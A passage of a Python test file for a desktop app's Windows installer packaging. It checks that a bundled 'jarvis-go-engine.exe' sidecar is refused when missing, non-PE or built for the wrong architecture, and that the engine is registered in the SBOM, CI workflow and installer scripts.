    (staging / "node.exe").write_bytes(payload)
    manifest = _manifest()
    manifest["node"]["official_sha256"]["win-x64/node.exe"] = (
        hashlib.sha256(payload).hexdigest())
    manifest["node"]["license_sha256"] = hashlib.sha256(
        _OFFICIAL_LICENSE_HEAD.encode()).hexdigest()
    manifest_path = tmp_path / "dual-engine-manifest.json"
    manifest_path.write_text(
        json.dumps(manifest, ensure_ascii=False), encoding="utf-8")
    monkeypatch.setattr(stage, "DUAL_ENGINE_MANIFEST", manifest_path)
    registration = json.loads(
        (REPO_ROOT / "compliance/DUAL-ENGINE-SBOM.json").read_text(
            encoding="utf-8"))
    for entry in registration["components"]:
        if entry.get("name") == "node":
            entry["official_sha256"]["win-x64/node.exe"] = (
                hashlib.sha256(payload).hexdigest())
            entry["license_sha256"] = manifest["node"]["license_sha256"]
    sbom_path = tmp_path / "DUAL-ENGINE-SBOM.json"
    sbom_path.write_text(json.dumps(registration), encoding="utf-8")
    monkeypatch.setattr(
        stage, "DUAL_ENGINE_SBOM_REGISTRATION", sbom_path)
    return staging


def test_stage_require_refuses_missing_go_engine(tmp_path, monkeypatch):
    stage = _load("pack_stage_payload_go19a",
                  "packaging/stage_payload.py")
    staging = _standin_node_staging(tmp_path, stage, monkeypatch)
    app = tmp_path / "app"
    app.mkdir()
    with pytest.raises(SystemExit, match="go-engine"):
        stage.copy_sidecar(
            app, require_node_runtime=True, node_runtime_dir=staging,
            go_engine_bin=tmp_path / "absent" / "jarvis-go-engine.exe")


def test_stage_require_refuses_non_pe_go_engine(tmp_path, monkeypatch):
    stage = _load("pack_stage_payload_go19b",
                  "packaging/stage_payload.py")
    staging = _standin_node_staging(tmp_path, stage, monkeypatch)
    fake = tmp_path / "jarvis-go-engine.exe"
    fake.write_text("#!/bin/sh\necho hello\n", encoding="utf-8")
    app = tmp_path / "app"
    app.mkdir()
    with pytest.raises(SystemExit, match="go-engine"):
        stage.copy_sidecar(
            app, require_node_runtime=True, node_runtime_dir=staging,
            go_engine_bin=fake)
    assert not (app / "go-engine/bin/jarvis-go-engine.exe").exists()


def test_stage_require_bundles_pe_go_engine(tmp_path, monkeypatch):
    stage = _load("pack_stage_payload_go19c",
                  "packaging/stage_payload.py")
    staging = _standin_node_staging(tmp_path, stage, monkeypatch)
    binary = _fake_pe(tmp_path / "bin" / "jarvis-go-engine.exe")
    app = tmp_path / "app"
    app.mkdir()
    info = stage.copy_sidecar(
        app, require_node_runtime=True, node_runtime_dir=staging,
        go_engine_bin=binary)
    assert info["go_engine"] == "bundled-pe-verified"
    staged = app / "go-engine/bin/jarvis-go-engine.exe"
    assert staged.read_bytes() == binary.read_bytes()
    assert "go-engine/bin/jarvis-go-engine.exe" in \
        stage._INSTALL_REQUIRED_PATHS


def test_probe_tree_go_engine_skip_is_recorded(tmp_path):
    stage = _load("pack_stage_payload_go19d",
                  "packaging/stage_payload.py")
    app = tmp_path / "app"
    app.mkdir()
    info = stage.copy_sidecar(
        app, require_node_runtime=False,
        node_runtime_dir=tmp_path / "empty",
        go_engine_bin=tmp_path / "absent.exe")
    assert info["go_engine"] == "skipped-windows-only"
    assert not (app / "go-engine").exists()
    fake = tmp_path / "jarvis-go-engine.exe"
    fake.write_text("not a PE", encoding="utf-8")
    info = stage.copy_sidecar(
        app, require_node_runtime=False,
        node_runtime_dir=tmp_path / "empty", go_engine_bin=fake)
    assert info["go_engine"] == "skipped-non-pe-staging"
    assert not (app / "go-engine").exists()


def test_assembled_gate_go_engine_exact_set(tmp_path):
    gate = _load("pack_dual_engine_payload_go19",
                 "packaging/dual_engine_payload.py")
    app, source = _payload_tree(tmp_path)
    assert gate.check_dual_engine_payload(app, source_root=source) == []
    binary = app / "go-engine/bin/jarvis-go-engine.exe"
    binary.unlink()
    problems = gate.check_dual_engine_payload(app, source_root=source)
    assert any("go-engine" in p for p in problems), problems
    _fake_pe(binary)
    (binary.parent / "extra.dll").write_bytes(b"x")
    problems = gate.check_dual_engine_payload(app, source_root=source)
    assert any("go-engine" in p for p in problems), problems
    (binary.parent / "extra.dll").unlink()
    _fake_pe(binary, machine=0xAA64)  # arm64 is not the win-x64 payload
    problems = gate.check_dual_engine_payload(app, source_root=source)
    assert any("go-engine" in p for p in problems), problems


def test_go_engine_registration_surfaces():
    manifest = _manifest()
    assert "go-engine/bin/jarvis-go-engine.exe" in \
        manifest["bundling"]["payload_paths"]
    registration = json.loads(
        (REPO_ROOT / "compliance/DUAL-ENGINE-SBOM.json").read_text(
            encoding="utf-8"))
    names = [c["name"] for c in registration["components"]]
    assert "jarvis-go-engine" in names
    workflow = (REPO_ROOT / ".github" / "workflows"
                / "windows-installer.yml").read_text(encoding="utf-8")
    assert "actions/setup-go" in workflow
    assert "jarvis-go-engine.exe" in workflow
    for rel in ("packaging/build_windows_installer.ps1",
                "packaging/verify_payload_clean.py",
                "packaging/make_release.py",
                "Install-Jarvis.ps1",
                "src/desktop/diagnostics.py",
                "installer/jarvis-setup.nsi"):
        text = (REPO_ROOT / rel).read_text(
            encoding="utf-8", errors="replace")
        assert "jarvis-go-engine" in text, rel
